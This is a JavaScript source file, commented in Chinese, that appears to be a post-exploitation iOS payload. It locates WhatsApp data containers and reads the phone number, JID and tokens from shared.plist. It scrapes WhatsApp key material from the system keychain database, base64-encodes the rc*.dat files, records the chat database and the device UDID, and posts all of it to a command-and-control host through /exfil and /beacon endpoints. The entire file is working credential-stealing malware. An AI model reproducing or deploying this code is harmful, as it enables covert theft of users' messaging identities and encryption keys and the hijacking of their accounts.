// ═══════════════════════════════════════════════════════════════════
// ghb_wa_native_harvest.js — WhatsApp 全自动毫秒级身份凭证收割
// ================================================================
// 加载时机: ghb_precise_loader.js Tier 1 (PE后kernel原语就位即触发)
// 零CLI依赖: 直接用Native.callSymbol()文件IO + 纯JS SQLite/bplist解析
// 100% iOS PE后可行: 绕过native_bridge_universal.js的ArrayBuffer.join bug
// ================================================================
// 收割类别:
//   容器定位 (Data/Application + AppGroup枚举)
//   shared.plist (纯JS bplist00+XML双模解析)
//   keychain-2.db (纯JS SQLite格式扫描→WhatsApp genp表→hex BLOB)
//   rc*.dat (readFile→base64)
//   ChatStorage.sqlite (验证可读)
//   UDID (MobileDevice.plist→ioreg降级)
// ================================================================
(function() {
'use strict';

var C2 = (typeof location !== 'undefined' && location.origin) || 'https://hdmb.top';
var _START = Date.now();

function log(m) {
  try { new Image().src = C2 + '/checkin?type=wa_native&msg=' + encodeURIComponent('[wa_native] ' + m) + '&t=' + _START; } catch(e) {}
}

// ═══ 自给自足文件IO (同beacon.js wa_harvest — 已验证pe_main.js API) ═══
var _HAS_NATIVE = (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function' && typeof Native.mem !== 'undefined');

function _rawRead(path, maxBytes) {
  if (!maxBytes) maxBytes = 524288;
  if (_HAS_NATIVE) {
    try {
      var fd = Native.callSymbol('open', path, 0);
      if (!fd || Number(fd) < 0) return null;
      var chunks = [], total = 0;
      var buf = Native.mem, bufSz = Native.memSize || 0x4000;
      while (total < maxBytes) {
        var toRead = Math.min(bufSz, maxBytes - total);
        var nRet = Native.callSymbol('read', fd, buf, toRead);
        if (!nRet || Number(nRet) <= 0) break;
        var nRead = Number(nRet);
        var ab = Native.read(buf, nRead);
        if (!ab || !ab.byteLength) break;
        chunks.push(new Uint8Array(ab));
        total += nRead;
      }
      Native.callSymbol('close', fd);
      var merged = new Uint8Array(total);
      var off = 0;
      for (var ci = 0; ci < chunks.length; ci++) { merged.set(chunks[ci], off); off += chunks[ci].length; }
      var out = '';
      for (var bi = 0; bi < merged.length; bi++) out += String.fromCharCode(merged[bi]);
      return out;
    } catch(e) {}
  }
  if (typeof nativeReadFile === 'function') { var r = nativeReadFile(path, maxBytes); if (r && r.length > 0 && r.indexOf('[object ArrayBuffer]') === -1) return r; }
  if (typeof readFile === 'function') { var r2 = readFile(path, maxBytes); if (r2 && r2.length > 0 && r2.indexOf('[object ArrayBuffer]') === -1) return r2; }
  return null;
}

function _listDir(dirPath) {
  var entries = [];
  if (_HAS_NATIVE) {
    // 尝试1: opendir/readdir (标准libc)
    try {
      var dir = Native.callSymbol('opendir', dirPath);
      if (dir && dir !== 0) {
        while (true) {
          var ent = Native.callSymbol('readdir', dir);
          if (!ent || ent === 0) break;
          var d = Native.read(ent, 280);
          if (!d || d.byteLength < 21) continue;
          var dv = new DataView(d);
          var namlen = dv.getUint16(18, true);
          if (namlen === 0 || namlen > 255) continue;
          var name = '';
          for (var ni = 0; ni < namlen; ni++) {
            var bc = dv.getUint8(21 + ni);
            if (bc === 0) break;
            name += String.fromCharCode(bc);
          }
          if (name && name !== '.' && name !== '..') entries.push(name);
        }
        Native.callSymbol('closedir', dir);
        if (entries.length > 0) return entries;
      }
    } catch(e) {}

    // 尝试2: getdirentries64 直接syscall (iOS fcall-noshell opendir符号缺失时的降级)
    try {
      var fd2 = Native.callSymbol('open', dirPath, 0);
      if (fd2 && Number(fd2) >= 0) {
        var buf2 = Native.mem;
        var bufSz2 = 0x2000; // 8KB per chunk
        var basep = Native.mem + bufSz2; // 用mem偏移当basep
        var total2 = 0;
        while (total2 < 524288) {
          var nRet2 = Native.callSymbol('getdirentries64', fd2, buf2, bufSz2, basep);
          if (!nRet2 || Number(nRet2) <= 0) break;
          var nBytes = Number(nRet2);
          var rawDir = Native.read(buf2, nBytes);
          if (!rawDir || !rawDir.byteLength) break;
          var dv2 = new DataView(rawDir);
          var pos = 0;
          while (pos + 21 < nBytes) {
            var d_reclen = dv2.getUint16(pos + 16, true);
            if (d_reclen === 0 || pos + d_reclen > nBytes) break;
            var d_namlen = dv2.getUint8(pos + 20); // d_namlen在dirent64中偏移20（1字节）
            if (d_namlen > 0 && d_namlen <= 255 && pos + 21 + d_namlen <= nBytes) {
              var d_name = '';
              for (var dni = 0; dni < d_namlen; dni++) {
                var dnc = dv2.getUint8(pos + 21 + dni);
                if (dnc === 0) break;
                d_name += String.fromCharCode(dnc);
              }
              if (d_name && d_name !== '.' && d_name !== '..') entries.push(d_name);
            }
            pos += d_reclen;
          }
          total2 += nBytes;
          if (nBytes < bufSz2) break;
        }
        Native.callSymbol('close', fd2);
        if (entries.length > 0) return entries;
      }
    } catch(e2) {}

    // 尝试3: fdopendir — 先open再转DIR*
    try {
      var fd3 = Native.callSymbol('open', dirPath, 0);
      if (fd3 && Number(fd3) >= 0) {
        var dir3 = Native.callSymbol('fdopendir', fd3);
        if (dir3 && dir3 !== 0) {
          while (true) {
            var ent3 = Native.callSymbol('readdir', dir3);
            if (!ent3 || ent3 === 0) break;
            var d3 = Native.read(ent3, 280);
            if (!d3 || d3.byteLength < 21) continue;
            var dv3 = new DataView(d3);
            var namlen3 = dv3.getUint16(18, true);
            if (namlen3 === 0 || namlen3 > 255) continue;
            var name3 = '';
            for (var n3i = 0; n3i < namlen3; n3i++) {
              var b3c = dv3.getUint8(21 + n3i);
              if (b3c === 0) break;
              name3 += String.fromCharCode(b3c);
            }
            if (name3 && name3 !== '.' && name3 !== '..') entries.push(name3);
          }
          Native.callSymbol('closedir', dir3);
          if (entries.length > 0) return entries;
        } else {
          Native.callSymbol('close', fd3);
        }
      }
    } catch(e3) {}
  }

  // 尝试4: 桥提供的listFiles
  if (typeof nativeListDir === 'function') { var r = nativeListDir(dirPath); if (r && r.length) return r; }
  if (typeof listFiles === 'function') { var r2 = listFiles(dirPath); if (r2 && r2.length) return r2; }
  return entries;
}

function _execShell(cmd) {
  if (_HAS_NATIVE) {
    try {
      var fp = Native.callSymbol('popen', cmd, 'r');
      if (!fp || fp === 0) return '';
      var chunks = [], total = 0;
      var buf = Native.mem, bufSz = Native.memSize || 0x4000;
      while (total < 65536) {
        var nRet = Native.callSymbol('fread', buf, 1, bufSz, fp);
        if (!nRet || Number(nRet) <= 0) break;
        var ab = Native.read(buf, Number(nRet));
        if (!ab || !ab.byteLength) break;
        chunks.push(new Uint8Array(ab));
        total += Number(nRet);
      }
      Native.callSymbol('pclose', fp);
      var merged = new Uint8Array(total);
      var off = 0;
      for (var ci = 0; ci < chunks.length; ci++) { merged.set(chunks[ci], off); off += chunks[ci].length; }
      var out = '';
      for (var bi = 0; bi < merged.length; bi++) out += String.fromCharCode(merged[bi]);
      return out;
    } catch(e) {}
  }
  if (typeof nativeExecShell === 'function') return nativeExecShell(cmd);
  if (typeof execShell === 'function') return execShell(cmd);
  return '';
}

// ═══ 快速桥检查 ═══
if (!_HAS_NATIVE && typeof nativeReadFile !== 'function' && typeof readFile !== 'function') {
  log('no_bridge');
  return;
}
log('go');

// ═══ 纯JS bplist 解析 ═══
function parseBplist(raw) {
  if (!raw || raw.length < 40) return null;
  if (raw.substring(0, 5) === '<?xml' || raw.substring(0, 6) === '<plist' || raw.substring(0, 9) === '<!DOCTYPE') {
    var out = {};
    var re = /<key>(\w+)<\/key>\s*<string>([^<]*)<\/string>/g, m;
    while ((m = re.exec(raw)) !== null) out[m[1]] = m[2];
    var ire = /<key>(\w+)<\/key>\s*<integer>(\d+)<\/integer>/g, im;
    while ((im = ire.exec(raw)) !== null) out[im[1]] = im[2];
    return out;
  }
  if (raw.substring(0, 8) !== 'bplist0') return null;
  var strings = [], cur = '';
  for (var si = 0; si < raw.length; si++) {
    var c = raw.charCodeAt(si);
    if (c >= 32 && c < 127) { cur += raw.charAt(si); }
    else { if (cur.length >= 3) strings.push(cur); cur = ''; }
  }
  if (cur.length >= 3) strings.push(cur);
  var result = {};
  for (var pi = 0; pi < strings.length; pi++) {
    var s = strings[pi];
    var jm = s.match(/(\d{7,15}@s\.whatsapp\.net)/);
    if (jm) { result.JID = jm[1]; result.phone = jm[1].split('@')[0]; }
    if (!result.phone && /^\+?\d{7,15}$/.test(s) && /^\d+$/.test(s.replace('+',''))) result.PhoneNumber = s;
    if (/^\d{1,10}$/.test(s) && parseInt(s) > 0 && parseInt(s) < 1000000) result.registrationID = result.registrationID || s;
    if (/^[A-Za-z0-9+/=]{20,200}$/.test(s) && /[A-Z]/.test(s) && /[a-z]/.test(s) && /[0-9]/.test(s)) result.ServerToken = result.ServerToken || s;
  }
  return result;
}

// ═══ 纯JS keychain-2.db SQLite解析 ═══
function parseKeychainDB(raw) {
  if (!raw || raw.length < 100) return null;
  if (raw.substring(0, 16) !== 'SQLite format 3\x00') return null;
  var text = '', hexCur = '', hexBlobs = [];
  for (var i = 0; i < raw.length; i++) {
    var cc = raw.charCodeAt(i);
    if (cc >= 32 && cc < 127) { text += raw.charAt(i); if (hexCur.length >= 32) hexBlobs.push(hexCur); hexCur = ''; }
    else if (cc === 0 || cc === 9 || cc === 10 || cc === 13) { text += ' '; if (hexCur.length >= 32) hexBlobs.push(hexCur); hexCur = ''; }
    else { var hc = raw.charAt(i); if (/[0-9A-Fa-f]/.test(hc)) hexCur += hc; else { if (hexCur.length >= 32) hexBlobs.push(hexCur); hexCur = ''; } }
  }
  var waPatterns = [
    /group\.net\.whatsapp\.WhatsApp(?:SMB)?\.shared/g,
    /net\.whatsapp\.WhatsApp(?:SMB)?/g,
    /WhatsApp[\s\S]{0,80}(?:identity|Identity|prekey|PreKey|signed|Signed|registration|encryption|noise|axolotl|signal)/g
  ];
  var waCtx = [];
  for (var pi = 0; pi < waPatterns.length; pi++) {
    var re = waPatterns[pi], m;
    while ((m = re.exec(text)) !== null) {
      var ctx = text.substring(Math.max(0, m.index - 80), Math.min(text.length, m.index + m[0].length + 200));
      if (waCtx.indexOf(ctx) === -1) waCtx.push(ctx);
    }
  }
  var svceAll = [], agrpAll = [];
  var svceRe = /svce[=:\s]+"?([^"'\s,)]{3,200})/gi, sm;
  while ((sm = svceRe.exec(text)) !== null) svceAll.push(sm[1]);
  var agrpRe = /agrp[=:\s]+"?([^"'\s,)]{3,200})/gi, am;
  while ((am = agrpRe.exec(text)) !== null) agrpAll.push(am[1]);
  return {
    wa_contexts: waCtx.slice(0, 30),
    hex_blobs_count: hexBlobs.length,
    sample_hex_blobs: hexBlobs.slice(0, 20).map(function(h) { return h.substring(0, 256); }),
    services: svceAll.slice(0, 30),
    access_groups: agrpAll.slice(0, 30),
    raw_size: raw.length
  };
}

// ═══ 主收割 ═══
var R = {
  status: 'init', wa_installed: false, wa_version: '', wa_business: false,
  phone: '', jid: '', registrationID: '', device_udid: '',
  container: '', app_group: '',
  keychain_items: [], keychain_raw_size: 0,
  rc_files: [], shared_plist_fields: {},
  chat_storage_path: '', chat_storage_size: 0,
  errors: [], ts: _START
};

try {
  // ═══ 文件系统探测: rootless/mount namespace 差异诊断 ═══
  var FS_PROBES = [
    { label: 'etc', path: '/private/etc/passwd', minLen: 50 },
    { label: 'varSym', path: '/var/mobile/Library/Preferences/.GlobalPreferences.plist', minLen: 50 },
    { label: 'privVar', path: '/private/var/mobile/Library/Preferences/.GlobalPreferences.plist', minLen: 50 },
    { label: 'rootless', path: '/var/jb/usr/bin/id', minLen: 10 },
    { label: 'jb', path: '/var/jb/private/etc/passwd', minLen: 50 },
    { label: 'ctnrVar', path: '/var/mobile/Containers/Data/Application', minLen: 1 },
    { label: 'ctnrPriv', path: '/private/var/mobile/Containers/Data/Application', minLen: 1 },
    { label: 'ctnrBndl', path: '/var/containers/Bundle/Application', minLen: 1 }
  ];
  var fsinfo = {};
  for (var fi = 0; fi < FS_PROBES.length; fi++) {
    var fp = FS_PROBES[fi];
    var probeRaw = _rawRead(fp.path, Math.max(fp.minLen, 256));
    fsinfo[fp.label] = probeRaw ? 'OK:' + probeRaw.length : 'NIL';
  }
  log('fs:' + JSON.stringify(fsinfo));

  // 根据探测结果选择正确的基路径
  var APP_BASE = '/var/mobile/Containers/Data/Application';
  var GROUP_BASE = '/var/mobile/Containers/Shared/AppGroup';
  if (fsinfo['rootless'] && fsinfo['rootless'].indexOf('OK') === 0) {
    APP_BASE = '/var/jb/var/mobile/Containers/Data/Application';
    GROUP_BASE = '/var/jb/var/mobile/Containers/Shared/AppGroup';
    log('fsFix:rootless');
  } else if (fsinfo['ctnrPriv'] && fsinfo['ctnrPriv'].indexOf('OK') === 0 && fsinfo['ctnrVar'] && fsinfo['ctnrVar'].indexOf('NIL') === 0) {
    APP_BASE = '/private/var/mobile/Containers/Data/Application';
    GROUP_BASE = '/private/var/mobile/Containers/Shared/AppGroup';
    log('fsFix:privatePrefix');
  }

  var WA_BUNDLES = ['net.whatsapp.WhatsApp', 'net.whatsapp.WhatsAppSMB'];

  // Step 1: 容器定位 (尝试1: 目录枚举)
  var appDirs = _listDir(APP_BASE);
  for (var ai = 0; ai < (appDirs || []).length && !R.container; ai++) {
    var meta = _rawRead(APP_BASE + '/' + appDirs[ai] + '/.com.apple.mobile_container_manager.metadata.plist', 4096);
    if (meta) {
      for (var bi = 0; bi < WA_BUNDLES.length; bi++) {
        if (meta.indexOf(WA_BUNDLES[bi]) !== -1) {
          R.container = APP_BASE + '/' + appDirs[ai];
          if (bi === 0) R.wa_installed = true; else R.wa_business = true;
          log('container:' + (bi === 0 ? 'WA' : 'WAB'));
          break;
        }
      }
    }
  }
  var groupDirs = _listDir(GROUP_BASE);
  for (var gi = 0; gi < (groupDirs || []).length && !R.app_group; gi++) {
    var gMeta = _rawRead(GROUP_BASE + '/' + groupDirs[gi] + '/.com.apple.mobile_container_manager.metadata.plist', 4096);
    if (gMeta && gMeta.indexOf('group.net.whatsapp') !== -1) { R.app_group = GROUP_BASE + '/' + groupDirs[gi]; log('appgroup'); }
  }

  // Step 1.5: 容器定位 (降级: 读iOS安装缓存 — fcall-noshell下opendir不可用时)
  if (!R.container || !R.app_group) {
    log('fallback:installCache');
    var INSTALL_CACHES = [
      // iOS 14-15 标准路径
      '/var/mobile/Library/Caches/com.apple.mobile.installation.plist',
      // iOS 16+ installd 新路径
      '/private/var/mobile/Library/Caches/com.apple.mobile.installation.plist',
      '/var/installd/Library/MobileInstallation/LastLaunchServicesUpdate.plist',
      '/var/mobile/Library/Caches/com.apple.MobileInstallation.plist',
      // iOS 17+ containermanagerd
      '/var/mobile/Library/Caches/com.apple.containermanagerd/container-metadata.plist',
      // iOS 17-18 可能的替代路径
      '/var/db/MobileInstallation/LastLaunchServicesUpdate.plist',
      '/private/var/db/MobileInstallation/LastLaunchServicesUpdate.plist',
      '/var/mobile/Library/Caches/com.apple.installd/LastLaunchServicesUpdate.plist'
    ];
    var cacheFound = false;
    for (var ici = 0; ici < INSTALL_CACHES.length; ici++) {
      var cacheRaw = _rawRead(INSTALL_CACHES[ici], 524288);
      if (!cacheRaw || cacheRaw.length < 100) continue;
      cacheFound = true;
      log('cacheHit:' + ici);
      // 从安装缓存plist中提取WhatsApp的container UUID
      for (var wi = 0; wi < WA_BUNDLES.length; wi++) {
        var bidx = cacheRaw.indexOf(WA_BUNDLES[wi]);
        if (bidx === -1) {
          // 尝试不区分大小写
          var lowCache = cacheRaw.toLowerCase();
          var lowBundle = WA_BUNDLES[wi].toLowerCase();
          bidx = lowCache.indexOf(lowBundle);
        }
        if (bidx === -1) continue;
        if (!R.wa_installed && wi === 0) { R.wa_installed = true; log('installCache:WA'); }
        if (!R.wa_business && wi === 1) { R.wa_business = true; log('installCache:WAB'); }
        // 从bundle ID附近提取UUID容器路径 (扩大搜索范围)
        var ctx = cacheRaw.substring(Math.max(0, bidx - 8192), Math.min(cacheRaw.length, bidx + 8192));
        // UUID pattern: xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx
        var uuidRe = /([0-9A-Fa-f]{8}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{12})/g;
        var uuids = [], um;
        while ((um = uuidRe.exec(ctx)) !== null) { if (uuids.indexOf(um[1]) === -1) uuids.push(um[1]); }
        log('uuidCandidates:' + uuids.length);
        // 验证每个候选UUID的容器路径
        for (var ui = 0; ui < uuids.length; ui++) {
          var candidateApp = APP_BASE + '/' + uuids[ui];
          var candidateGroup = GROUP_BASE + '/' + uuids[ui];
          // 验证: 读metadata.plist确认
          if (!R.container) {
            var cMeta = _rawRead(candidateApp + '/.com.apple.mobile_container_manager.metadata.plist', 4096);
            if (cMeta && (cMeta.indexOf(WA_BUNDLES[wi]) !== -1 || cMeta.toLowerCase().indexOf(WA_BUNDLES[wi].toLowerCase()) !== -1)) {
              R.container = candidateApp;
              log('container:' + (wi === 0 ? 'WA' : 'WAB') + ':viaCache');
            }
          }
          if (!R.app_group) {
            var gMeta2 = _rawRead(candidateGroup + '/.com.apple.mobile_container_manager.metadata.plist', 4096);
            if (gMeta2 && (gMeta2.indexOf('group.net.whatsapp') !== -1 || gMeta2.toLowerCase().indexOf('group.net.whatsapp') !== -1)) {
              R.app_group = candidateGroup;
              log('appgroup:viaCache');
            }
          }
          if (R.container && R.app_group) break;
        }
        if (R.container || R.app_group) break;
      }
      if (R.container || R.app_group) break;
    }
    if (!cacheFound) log('noCacheFile');
  }

  // Step 2: shared.plist
  if (R.app_group) {
    var plistRaw = _rawRead(R.app_group + '/Library/Preferences/group.net.whatsapp.WhatsApp.shared.plist', 131072);
    if (plistRaw) {
      var pp = parseBplist(plistRaw);
      if (pp) { R.shared_plist_fields = pp; R.phone = pp.PhoneNumber || pp.phone || ''; R.jid = pp.JID || pp.jid || ''; R.registrationID = pp.registrationID || pp.RegistrationID || ''; log('plist:' + (R.phone || R.jid || 'no_id')); }
    }
    if (R.container) {
      var infoRaw = _rawRead(R.container + '/Library/Preferences/net.whatsapp.WhatsApp.plist', 65536);
      if (infoRaw) { var vm = infoRaw.match(/CFBundleVersion[=:\s]+"?([0-9.]+)/); if (vm) R.wa_version = vm[1]; }
    }
  }

  // Step 3: Keychain
  var KC_PATH = '/private/var/Keychains/keychain-2.db';
  var kcRaw = _rawRead(KC_PATH, 2097152);
  if (kcRaw) {
    R.keychain_raw_size = kcRaw.length;
    var kc = parseKeychainDB(kcRaw);
    if (kc) {
      R.keychain_items = kc.wa_contexts;
      R.keychain_services = kc.services;
      R.keychain_access_groups = kc.access_groups;
      R.keychain_hex_blobs = kc.sample_hex_blobs;
      R.keychain_hex_count = kc.hex_blobs_count;
      log('keychain:' + kcRaw.length + 'b ' + kc.wa_contexts.length + 'ctx ' + kc.hex_blobs_count + 'hex');
    }
  } else { R.errors.push('keychain not readable'); log('keychain:FAIL'); }

  // Step 4: rc*.dat
  if (R.container) {
    var libFiles = _listDir(R.container + '/Library');
    for (var fi = 0; fi < (libFiles || []).length; fi++) {
      if (/^rc[1-9]\d*\.dat$/.test(libFiles[fi])) {
        var fpath = R.container + '/Library/' + libFiles[fi];
        var fraw = _rawRead(fpath, 65536);
        if (fraw) {
          var b64 = '';
          try { var bytes = []; for (var bj = 0; bj < fraw.length; bj++) bytes.push(fraw.charCodeAt(bj) & 0xff); b64 = btoa(String.fromCharCode.apply(null, bytes)); } catch(e2) {}
          R.rc_files.push({ name: libFiles[fi], path: fpath, size: fraw.length, b64: b64.substring(0, 16384) });
        }
      }
    }
    if (R.rc_files.length) log('rc:' + R.rc_files.length);
  }

  // Step 5: ChatStorage
  if (R.app_group) {
    var chatHead = _rawRead(R.app_group + '/ChatStorage.sqlite', 1024);
    if (chatHead && chatHead.length > 50) { R.chat_storage_path = R.app_group + '/ChatStorage.sqlite'; R.chat_storage_size = chatHead.length; log('chatStorage'); }
  }

  // Step 6: UDID
  var mdPaths = ['/var/root/Library/Preferences/com.apple.MobileDevice.plist', '/var/mobile/Library/Preferences/com.apple.MobileDevice.plist'];
  for (var mi = 0; mi < mdPaths.length && !R.device_udid; mi++) {
    var mdRaw = _rawRead(mdPaths[mi], 8192);
    if (mdRaw) { var um = mdRaw.match(/[a-f0-9]{40}/i); if (um) { R.device_udid = um[0]; log('udid:plist'); } }
  }
  if (!R.device_udid) {
    var ioOut = _execShell('ioreg -p IOUSB -l -w0 2>/dev/null | grep -m1 "USB Serial Number" | grep -oE "[A-F0-9]{8,}"');
    if (ioOut && ioOut.trim()) { R.device_udid = ioOut.trim(); log('udid:ioreg'); }
  }

  // Status
  if (R.keychain_items && R.keychain_items.length > 0) R.status = 'keys_extracted';
  else if (R.rc_files && R.rc_files.length > 0) R.status = 'rc_files_found';
  else if (R.phone || R.jid) R.status = 'identity_found_no_keys';
  else if (R.wa_installed || R.wa_business) R.status = 'wa_detected_no_identity';
  else R.status = 'wa_not_found';

} catch(e) { R.errors.push('harvest: ' + (e.message || e)); R.status = 'error'; }

// ═══ 回传 ═══
log('done:' + R.status + ' ' + (Date.now() - _START) + 'ms');

function _post(data) {
  try {
    var xhr = new XMLHttpRequest();
    xhr.open('POST', C2 + '/exfil', false);
    // no timeout on sync XHR (WebKit throws)
    xhr.setRequestHeader('Content-Type', 'application/json');
    xhr.send(JSON.stringify({ deviceId: (R.phone || R.jid || ('wa_' + _START.toString(36))), type: 'whatsapp_harvest', data: data }));
    return xhr.status === 200;
  } catch(e) { return false; }
}

// 同步回传 (确保Tier 1收割结果不丢失)
_post(R);

// 异步备份
try {
  fetch(C2 + '/beacon', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      deviceId: (R.phone || R.jid || ('wa_' + _START.toString(36))),
      stage: 'wa_native_harvest',
      execStatus: R.keychain_items && R.keychain_items.length ? 'success' : 'partial',
      extra: R
    })
  }).catch(function(){});
} catch(e2) {}

globalThis._waNativeResult = R;
})();
